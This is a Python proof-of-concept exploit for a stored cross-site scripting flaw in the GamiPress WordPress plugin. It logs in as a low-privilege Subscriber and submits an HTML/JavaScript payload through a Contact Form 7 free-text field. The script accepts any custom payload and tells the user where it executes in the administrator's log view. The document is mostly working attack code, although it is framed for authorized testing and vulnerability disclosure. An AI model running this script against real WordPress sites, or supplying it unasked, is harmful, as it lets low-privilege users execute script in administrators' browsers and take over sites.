#!/usr/bin/env python3
"""
GamiPress <= 8.1.8 - Subscriber Stored XSS via Contact Form 7 "free text" field
================================================================================

What it does
------------
1. Logs in to WordPress as a low-privileged user (Subscriber).
2. Fetches a page that contains a Contact Form 7 form with a checkbox/radio
   that uses the CF7 "free_text" option.
3. Submits the form natively (non-AJAX) with an XSS payload in the free-text
   input. GamiPress stores the raw array value in the log meta.
4. When an administrator opens GamiPress -> Logs -> Edit, the payload is
   rendered unescaped by GamiPress' "advanced_select" CMB2 field type.

Usage
-----
    python3 poc.py --url=http://target/poc-form/

Credentials are read from --user/--password, from the WP_USER/WP_PASS
environment variables, or prompted interactively when omitted:

    python3 poc.py --url=http://target/poc-form/ --user=attacker --password=secret

Optional:
    --login-url   Override auto-detected wp-login.php URL.
    --payload     Custom XSS payload (default: alert(document.domain)).
    --field       CF7 field name (default: auto-detected).
    --value       Checkbox/radio value to select (default: first one).
    --form-id     CF7 form ID if the page contains multiple forms.
    --insecure    Skip TLS certificate verification.
    --verbose     Print extra debugging details.

Requirements
------------
    pip install requests

For authorized security testing only.
"""

from __future__ import annotations

import argparse
import getpass
import os
import re
import sys
from html.parser import HTMLParser
from urllib.parse import urljoin, urlparse

try:
    import requests
except ImportError:
    sys.exit("[-] The 'requests' package is required: pip install requests")


DEFAULT_PAYLOAD = '</option></select><img src=x onerror=alert(document.domain)>'
DEFAULT_TIMEOUT = 20
USER_AGENT = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
    "AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36"
)


class CF7FormParser(HTMLParser):
    """Collect <form> tags and their <input> elements."""

    def __init__(self) -> None:
        super().__init__(convert_charrefs=True)
        self.forms: list[dict] = []
        self._current: dict | None = None

    def handle_starttag(self, tag: str, attrs: list[tuple[str, str | None]]) -> None:
        tag = tag.lower()
        if tag == "form":
            self._current = {"attrs": dict(attrs), "inputs": []}
            self.forms.append(self._current)
        elif tag == "input" and self._current is not None:
            self._current["inputs"].append(dict(attrs))

    def handle_startendtag(self, tag: str, attrs: list[tuple[str, str | None]]) -> None:
        self.handle_starttag(tag, attrs)

    def handle_endtag(self, tag: str) -> None:
        if tag.lower() == "form":
            self._current = None


def log(message: str) -> None:
    print(message, flush=True)


def fail(message: str) -> "None":
    log(f"[-] {message}")
    sys.exit(1)


def strip_tags(value: str) -> str:
    return re.sub(r"<[^>]+>", "", value or "").strip()


def origin_of(url: str) -> str:
    parsed = urlparse(url)
    return f"{parsed.scheme}://{parsed.netloc}"


def detect_login_url(
    session: requests.Session,
    target_url: str,
    html: str,
    explicit: str | None,
    timeout: int,
    verify: bool,
) -> str:
    """Try to locate wp-login.php for root and sub-directory installs."""

    if explicit:
        return explicit

    if "wp-login.php" in target_url:
        parsed = urlparse(target_url)
        return f"{parsed.scheme}://{parsed.netloc}{parsed.path}"

    # Look for a direct login link in the page.
    match = re.search(r'href=["\']([^"\']*wp-login\.php[^"\']*)', html or "", re.I)
    if match:
        return urljoin(target_url, match.group(1))

    # WordPress exposes a REST discovery link: <link rel="https://api.w.org/" href=".../wp-json/">
    match = re.search(
        r'<link[^>]+rel=["\']https://api\.w\.org/["\'][^>]+href=["\']([^"\']+)',
        html or "",
        re.I,
    )
    if not match:
        match = re.search(
            r'<link[^>]+href=["\']([^"\']+)["\'][^>]+rel=["\']https://api\.w\.org/["\']',
            html or "",
            re.I,
        )
    if match:
        api_root = match.group(1).split("wp-json")[0]
        return urljoin(api_root, "wp-login.php")

    # Fall back to trying each parent path of the target URL.
    parsed = urlparse(target_url)
    parts = [part for part in parsed.path.strip("/").split("/") if part]

    for index in range(len(parts), -1, -1):
        prefix = "/" + "/".join(parts[:index]) if index else ""
        candidate = f"{parsed.scheme}://{parsed.netloc}{prefix}/wp-login.php"
        try:
            response = session.get(
                candidate,
                timeout=timeout,
                verify=verify,
                allow_redirects=True,
            )
            if response.status_code == 200 and (
                "user_login" in response.text or "wp-login" in response.url
            ):
                return candidate
        except requests.RequestException:
            continue

    fail(
        "Could not auto-detect wp-login.php. Re-run with "
        "--login-url=http://target/wp-login.php"
    )

    return ""  # Unreachable.


def login(
    session: requests.Session,
    login_url: str,
    target_url: str,
    username: str,
    password: str,
    timeout: int,
    verify: bool,
) -> None:
    # Set the WordPress test cookie first.
    session.get(login_url, timeout=timeout, verify=verify)

    response = session.post(
        login_url,
        data={
            "log": username,
            "pwd": password,
            "wp-submit": "Log In",
            "redirect_to": target_url,
            "testcookie": "1",
        },
        headers={"User-Agent": USER_AGENT, "Referer": login_url},
        timeout=timeout,
        verify=verify,
        allow_redirects=True,
    )

    logged_in = any(
        cookie.name.startswith("wordpress_logged_in")
        for cookie in session.cookies
    )

    if not logged_in:
        match = re.search(
            r'id=["\']login_error["\'][^>]*>(.*?)</div>',
            response.text,
            re.S | re.I,
        )
        reason = strip_tags(match.group(1)) if match else "unknown login error"
        fail(f"Login failed for user '{username}': {reason}")

    log(f"[+] Logged in as '{username}'")


def find_cf7_form(forms: list[dict], form_id: str | None) -> tuple[dict, dict]:
    matches: list[tuple[dict, dict]] = []

    for form in forms:
        hidden = {
            item.get("name"): item.get("value", "")
            for item in form["inputs"]
            if item.get("name") and (item.get("type") or "").lower() == "hidden"
        }
        if "_wpcf7" in hidden:
            if form_id is None or hidden["_wpcf7"] == str(form_id):
                matches.append((form, hidden))

    if not matches:
        fail(
            "No Contact Form 7 form was found on the page. Make sure the page "
            "contains a rendered [contact-form-7] shortcode (not loaded via JS)."
        )

    if len(matches) > 1 and form_id is None:
        ids = ", ".join(hidden["_wpcf7"] for _, hidden in matches)
        log(f"[!] Multiple CF7 forms found ({ids}); using the first one.")
        log("    Use --form-id=<id> to choose another one.")

    return matches[0]


def pick_free_text_input(inputs: list[dict], field: str | None) -> dict:
    expected_name = f"_wpcf7_free_text_{field}" if field else None

    for item in inputs:
        name = item.get("name") or ""
        classes = item.get("class") or ""
        if (item.get("type") or "").lower() != "text":
            continue
        if expected_name and name == expected_name:
            return item
        if not field and (
            "wpcf7-free-text" in classes or name.startswith("_wpcf7_free_text_")
        ):
            return item

    fail(
        "No CF7 free-text input found. The form must use the CF7 'free_text' "
        "option, e.g.:\n"
        '    [checkbox poc-field free_text "Allowed value"]\n'
        "Note: CF7 options must come BEFORE values. The tag "
        '[checkbox poc-field "Allowed value" free_text] is invalid.'
    )

    return {}  # Unreachable.


def pick_control_input(
    inputs: list[dict],
    field: str,
    value: str | None,
) -> dict:
    candidates = []
    for item in inputs:
        if (item.get("type") or "").lower() not in ("checkbox", "radio"):
            continue
        name = item.get("name") or ""
        if name in (field, f"{field}[]"):
            candidates.append(item)

    if value is not None:
        candidates = [item for item in candidates if item.get("value") == value]

    if not candidates:
        fail(
            f"No checkbox/radio named '{field}'"
            + (f" with value '{value}'" if value else "")
            + " was found. Check the CF7 form definition."
        )

    return candidates[0]


def extract_cf7_message(html: str) -> str:
    match = re.search(
        r'class=["\'][^"\']*wpcf7-response-output[^"\']*["\'][^>]*>(.*?)</div>',
        html,
        re.S | re.I,
    )
    if match:
        return strip_tags(match.group(1))

    for text in (
        "Thank you for your message",
        "There was an error trying to send your message",
        "One or more fields have an error",
    ):
        if text.lower() in (html or "").lower():
            return text

    return ""


def main() -> None:
    parser = argparse.ArgumentParser(
        description="GamiPress <= 8.1.8 Subscriber Stored XSS PoC (CF7 free text)",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=(
            "Admin setup (lab):\n"
            "  1. Activate GamiPress and Contact Form 7.\n"
            "  2. Create a CF7 form containing:\n"
            '         [checkbox poc-field free_text "Allowed value"]\n'
            '         [submit "Submit"]\n'
            "     and embed it on a page.\n"
            "  3. Enable event logging with a GamiPress requirement that listens\n"
            "     to 'Submit a specific field value', or for a lab, add\n"
            "     add_filter( 'gamipress_log_all_events', '__return_true' );\n"
            "  4. Create a Subscriber account for the attacker.\n"
        ),
    )
    parser.add_argument("--url", required=True, help="Page URL containing the CF7 form")
    parser.add_argument("--user", "--username", dest="user", help="Attacker username (prompted if omitted)")
    parser.add_argument("--password", help="Attacker password (prompted if omitted)")
    parser.add_argument("--login-url", help="Explicit wp-login.php URL")
    parser.add_argument("--payload", default=DEFAULT_PAYLOAD, help="XSS payload")
    parser.add_argument("--field", help="CF7 field name (auto-detected by default)")
    parser.add_argument("--value", help="Checkbox/radio value to select")
    parser.add_argument("--form-id", help="CF7 form ID if multiple forms exist")
    parser.add_argument("--timeout", type=int, default=DEFAULT_TIMEOUT)
    parser.add_argument("--insecure", action="store_true", help="Disable TLS verification")
    parser.add_argument("--verbose", action="store_true")
    args = parser.parse_args()

    # Credentials can be passed via CLI, environment variables, or an
    # interactive prompt so the minimal invocation is just --url.
    username = args.user or os.environ.get("WP_USER")
    password = args.password or os.environ.get("WP_PASS")

    if not username:
        if sys.stdin.isatty():
            username = input("WordPress username: ").strip()
        else:
            fail("Missing username. Use --user, WP_USER, or run interactively.")

    if not password:
        if sys.stdin.isatty():
            password = getpass.getpass("WordPress password: ")
        else:
            fail("Missing password. Use --password, WP_PASS, or run interactively.")

    verify = not args.insecure
    if verify is False:
        try:
            import urllib3

            urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
        except Exception:
            pass

    session = requests.Session()
    session.headers.update({"User-Agent": USER_AGENT})

    # Probe the page first (the form page is normally public) to detect the
    # WordPress login URL and validate that a CF7 form is present.
    try:
        probe = session.get(
            args.url,
            timeout=args.timeout,
            verify=verify,
            allow_redirects=True,
        )
    except requests.RequestException as exc:
        fail(f"Could not reach {args.url}: {exc}")

    if "wp-login.php" in probe.url:
        # The page is protected; use the redirected login URL.
        parsed = urlparse(probe.url)
        login_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"
    else:
        login_url = detect_login_url(
            session,
            args.url,
            probe.text,
            args.login_url,
            args.timeout,
            verify,
        )

    if args.verbose:
        log(f"[*] Login URL: {login_url}")

    login(
        session,
        login_url,
        args.url,
        username,
        password,
        args.timeout,
        verify,
    )

    # Fetch the target page as the authenticated user.
    try:
        page = session.get(
            args.url,
            timeout=args.timeout,
            verify=verify,
            allow_redirects=True,
        )
    except requests.RequestException as exc:
        fail(f"Could not fetch the target page after login: {exc}")

    html_parser = CF7FormParser()
    html_parser.feed(page.text)

    form, hidden = find_cf7_form(html_parser.forms, args.form_id)
    inputs = form["inputs"]

    free_text = pick_free_text_input(inputs, args.field)
    free_text_name = free_text.get("name") or ""

    field_name = args.field or free_text_name[len("_wpcf7_free_text_"):]
    if not field_name:
        fail("Could not determine the CF7 field name. Use --field=<name>.")

    control = pick_control_input(inputs, field_name, args.value)
    selected_value = control.get("value") or ""

    log(f"[+] CF7 form #{hidden.get('_wpcf7')} found on {args.url}")
    log(f"[+] Field: {field_name}")
    log(f"[+] Control: {control.get('name')} = {selected_value}")
    log(f"[+] Free text input: {free_text_name}")
    log(f"[+] Payload: {args.payload}")

    # Build the native (non-AJAX) form submission.
    data: list[tuple[str, str]] = []
    for item in inputs:
        if (item.get("type") or "").lower() == "hidden" and item.get("name"):
            data.append((item["name"], item.get("value") or ""))

    data.append((control.get("name") or f"{field_name}[]", selected_value))
    data.append((free_text_name, args.payload))

    action = form["attrs"].get("action") or ""
    if not action or action.startswith("#"):
        post_url = args.url
    else:
        post_url = urljoin(args.url, action)

    headers = {
        "Referer": args.url,
        "Origin": origin_of(args.url),
    }

    try:
        response = session.post(
            post_url,
            data=data,
            headers=headers,
            timeout=args.timeout,
            verify=verify,
            allow_redirects=True,
        )
    except requests.RequestException as exc:
        fail(f"Form submission failed: {exc}")

    message = extract_cf7_message(response.text)
    log(f"[+] HTTP {response.status_code}")
    if message:
        log(f"[+] CF7 response: {message}")

    lowered = message.lower()
    if (
        "thank you" in lowered
        or "error trying to send" in lowered
        or "has been sent" in lowered
    ):
        log(
            "[+] Payload accepted. Both 'mail_sent' and 'mail_failed' make "
            "GamiPress log the trigger."
        )
    elif "one or more fields" in lowered or "validation" in lowered:
        log(
            "[!] The form rejected the submission. Verify the CF7 tag syntax:\n"
            '    [checkbox poc-field free_text "Allowed value"]'
        )
    else:
        log(
            "[!] Could not clearly determine the CF7 status. Check the page "
            "response manually."
        )

    parsed_target = urlparse(login_url)
    wp_root = parsed_target.path.rsplit("/wp-login.php", 1)[0]
    logs_url = (
        f"{parsed_target.scheme}://{parsed_target.netloc}"
        f"{wp_root}/wp-admin/admin.php?page=gamipress_logs"
    )

    log("")
    log("[*] Admin verification:")
    log(f"    {logs_url}")
    log('    Open the newest "Submit a specific field value" log -> Edit.')
    log("    The XSS executes in Extra Data -> Field value.")
    log("    Stored meta key: _gamipress_field_value")


if __name__ == "__main__":
    main()
